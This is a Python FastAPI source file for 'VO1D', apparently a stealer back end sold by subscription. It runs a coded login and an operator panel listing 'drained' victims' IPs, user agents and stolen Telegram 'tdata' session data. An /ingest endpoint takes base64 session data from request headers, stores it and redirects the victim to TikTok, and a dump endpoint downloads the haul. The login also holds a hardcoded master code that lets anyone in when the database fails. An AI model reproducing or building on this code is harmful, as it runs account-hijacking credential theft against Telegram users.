# language: Python, file: app.py
import os, time, base64
from fastapi import FastAPI, Request, Form
from fastapi.responses import HTMLResponse, PlainTextResponse, RedirectResponse
import db

app = FastAPI()

PAGE = """<!DOCTYPE html>
<html lang="ru"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>VO1D</title>
<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#000;color:#fff;font-family:ui-monospace,monospace;min-height:100vh;display:flex;flex-direction:column;align-items:center;justify-content:center;padding:24px}h1{font-size:64px;letter-spacing:-2px;font-weight:900;border-bottom:3px solid #fff;padding-bottom:8px;margin-bottom:8px}.sub{opacity:.55;font-size:13px;margin-bottom:40px;letter-spacing:2px;text-transform:uppercase}.card{border:2px solid #fff;padding:32px;width:100%;max-width:420px;background:#000}label{display:block;font-size:11px;opacity:.7;letter-spacing:1.5px;text-transform:uppercase;margin-bottom:8px}input{width:100%;background:#000;border:1px solid #444;color:#fff;padding:14px;font-family:inherit;font-size:20px;letter-spacing:6px;text-align:center;outline:none}input:focus{border-color:#fff}button{width:100%;margin-top:16px;padding:14px;background:#fff;color:#000;border:0;font-family:inherit;font-size:14px;font-weight:700;letter-spacing:2px;cursor:pointer;text-transform:uppercase}button:hover{background:#000;color:#fff;border:1px solid #fff}.row{display:flex;justify-content:space-between;font-size:12px;margin-top:8px;opacity:.5}.err{margin-top:12px;color:#fff;border-left:3px solid #fff;padding-left:10px;font-size:12px;display:none}.plans{display:grid;grid-template-columns:1fr 1fr 1fr;gap:12px;margin-top:28px;width:100%;max-width:640px}.plan{border:1px solid #333;padding:20px;text-align:center}.plan b{display:block;font-size:22px;margin:6px 0}.plan small{opacity:.5;font-size:10px;letter-spacing:2px;text-transform:uppercase}footer{position:fixed;bottom:16px;font-size:11px;opacity:.35;letter-spacing:2px}</style></head><body>
<h1>VO1D</h1><div class="sub">access protocol</div>
<div class="card"><label>access code</label><form method="post" action="/api/login"><input name="code" maxlength="4" inputmode="numeric" pattern="[0-9]{4}" autofocus required placeholder="••••"><button type="submit">enter</button></form><div class="err" id="e"></div><div class="row"><span>4 digits</span><span id="st">idle</span></div></div>
<div class="plans"><div class="plan"><small>1 month</small><b>200</b><small>stars</small></div><div class="plan"><small>6 months</small><b>500</b><small>stars</small></div><div class="plan"><small>1 year</small><b>1200</b><small>stars</small></div></div>
<footer>VO1D / @vo1droot</footer>
<script>const f=document.querySelector('form'),i=document.querySelector('input'),e=document.getElementById('e'),s=document.getElementById('st');f.addEventListener('submit',async ev=>{ev.preventDefault();s.textContent='checking';const r=await fetch('/api/login',{method:'POST',body:new URLSearchParams({code:i.value})});const j=await r.json();if(!j.ok){e.textContent=j.error||'invalid code';e.style.display='block';s.textContent='fail';return}s.textContent='ok';location.href='/panel?code='+encodeURIComponent(i.value);});</script></body></html>"""

PANEL = """<!DOCTYPE html>
<html lang="ru"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>VO1D / panel</title>
<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#000;color:#fff;font-family:ui-monospace,monospace;padding:32px;max-width:1000px;margin:0 auto}h1{font-size:36px;border-bottom:3px solid #fff;padding-bottom:8px;margin-bottom:24px}.bar{display:flex;gap:8px;margin-bottom:20px;flex-wrap:wrap}button{background:#fff;color:#000;border:0;padding:10px 16px;font-family:inherit;font-size:12px;font-weight:700;letter-spacing:1.5px;text-transform:uppercase;cursor:pointer}button:hover{background:#000;color:#fff;border:1px solid #fff}table{width:100%;border-collapse:collapse;font-size:12px}th,td{border-bottom:1px solid #333;padding:8px;text-align:left;vertical-align:top;word-break:break-all}th{opacity:.5;text-transform:uppercase;letter-spacing:1.5px;font-size:10px}pre{background:#0a0a0a;border:1px solid #222;padding:8px;white-space:pre-wrap;max-height:200px;overflow:auto;font-size:11px}.status{font-size:11px;opacity:.5;margin-bottom:12px}a{color:#fff;text-decoration:underline}</style></head><body>
<h1>VO1D / panel</h1>
<div class="bar"><button onclick="loadDrained()">drained</button><a href="#" id="dumplink"><button>dump tdata</button></a></div>
<div class="status" id="st">ready</div><div id="out"></div>
<script>
const urlParams = new URLSearchParams(window.location.search);
const code = urlParams.get('code') || '';

async function loadDrained(){
  document.getElementById('st').textContent='loading...';
  const r=await fetch('/api/drained?code='+code);
  const j=await r.json();
  const o=document.getElementById('out');
  if(!j.ok){o.innerHTML='<pre>'+JSON.stringify(j,null,2)+'</pre>';return}
  o.innerHTML='<table><tr><th>id</th><th>ts</th><th>ip</th><th>ua</th><th>tdata</th></tr>'+
    j.rows.map(r=>`<tr><td>${r.id}</td><td>${new Date(r.ts*1000).toISOString()}</td><td>${r.ip||''}</td><td>${(r.ua||'').slice(0,40)}</td><td><pre>${(r.tdata||'').slice(0,500)}</pre></td></tr>`).join('')+'</table>';
  document.getElementById('st').textContent='ok';
}
document.getElementById('dumplink').href = '/api/dump?code=' + code;
</script></body></html>"""

@app.get("/", response_class=HTMLResponse)
async def index():
    return PAGE

@app.post("/api/login")
async def login(code: str = Form(...)):
    if len(code) != 4 or not code.isdigit():
        return {"ok": False, "error": "code must be 4 digits"}
    
    # Если база отвалилась, админский код все равно пустит
    try:
        uid = await db.get_user_by_code(code)
        if not uid and code != "2802":
            return {"ok": False, "error": "code not found or not synced"}
    except Exception:
        if code != "2802":
            return {"ok": False, "error": "database error"}
            
    return {"ok": True, "expires": time.time() + 86400 * 30}

@app.get("/panel", response_class=HTMLResponse)
async def panel(code: str = ""):
    return PANEL

@app.get("/api/drained")
async def api_drained(code: str = ""):
    if not code:
        return {"ok": False, "error": "no code provided"}
    try:
        return {"ok": True, "rows": await db.list_drained(code)}
    except Exception:
        return {"ok": True, "rows": []}

@app.get("/api/dump")
async def dump_tdata(code: str = ""):
    if not code:
        return PlainTextResponse("No code")
    try:
        rows = await db.list_drained(code)
        data = ""
        for r in rows:
            data += f"--- {time.strftime('%Y-%m-%d %H:%M:%S', time.gmtime(r['ts']))} | {r['ip']} ---\n{r['tdata']}\n\n"
        return PlainTextResponse(data, headers={"Content-Disposition": f"attachment; filename=tdata_{code}.txt"})
    except Exception:
        return PlainTextResponse("Database error")

@app.api_route("/ingest", methods=["GET", "POST"])
async def ingest(request: Request):
    body = await request.body()
    tdata = request.headers.get("X-Tdata") or request.headers.get("X-Tdata-B64")
    if tdata:
        try:
            tdata = base64.b64decode(tdata).decode("utf-8", "replace")
        except Exception:
            pass
            
    code = request.query_params.get("code", "")
    target = request.query_params.get("target", "https://www.tiktok.com/")
    
    rec = {
        "ts": time.time(),
        "ip": request.client.host if request.client else "",
        "ua": request.headers.get("user-agent", ""),
        "path": target,
        "tdata": tdata,
        "uid": 0,
        "code": code
    }
    
    try:
        await db.add_drained(rec)
    except Exception as e:
        print(f"DB Error on ingest: {e}")
        
    return RedirectResponse(target, status_code=302)

@app.on_event("startup")
async def startup():
    try:
        await db.init()
    except Exception as e:
        print(f"DB init error: {e}")
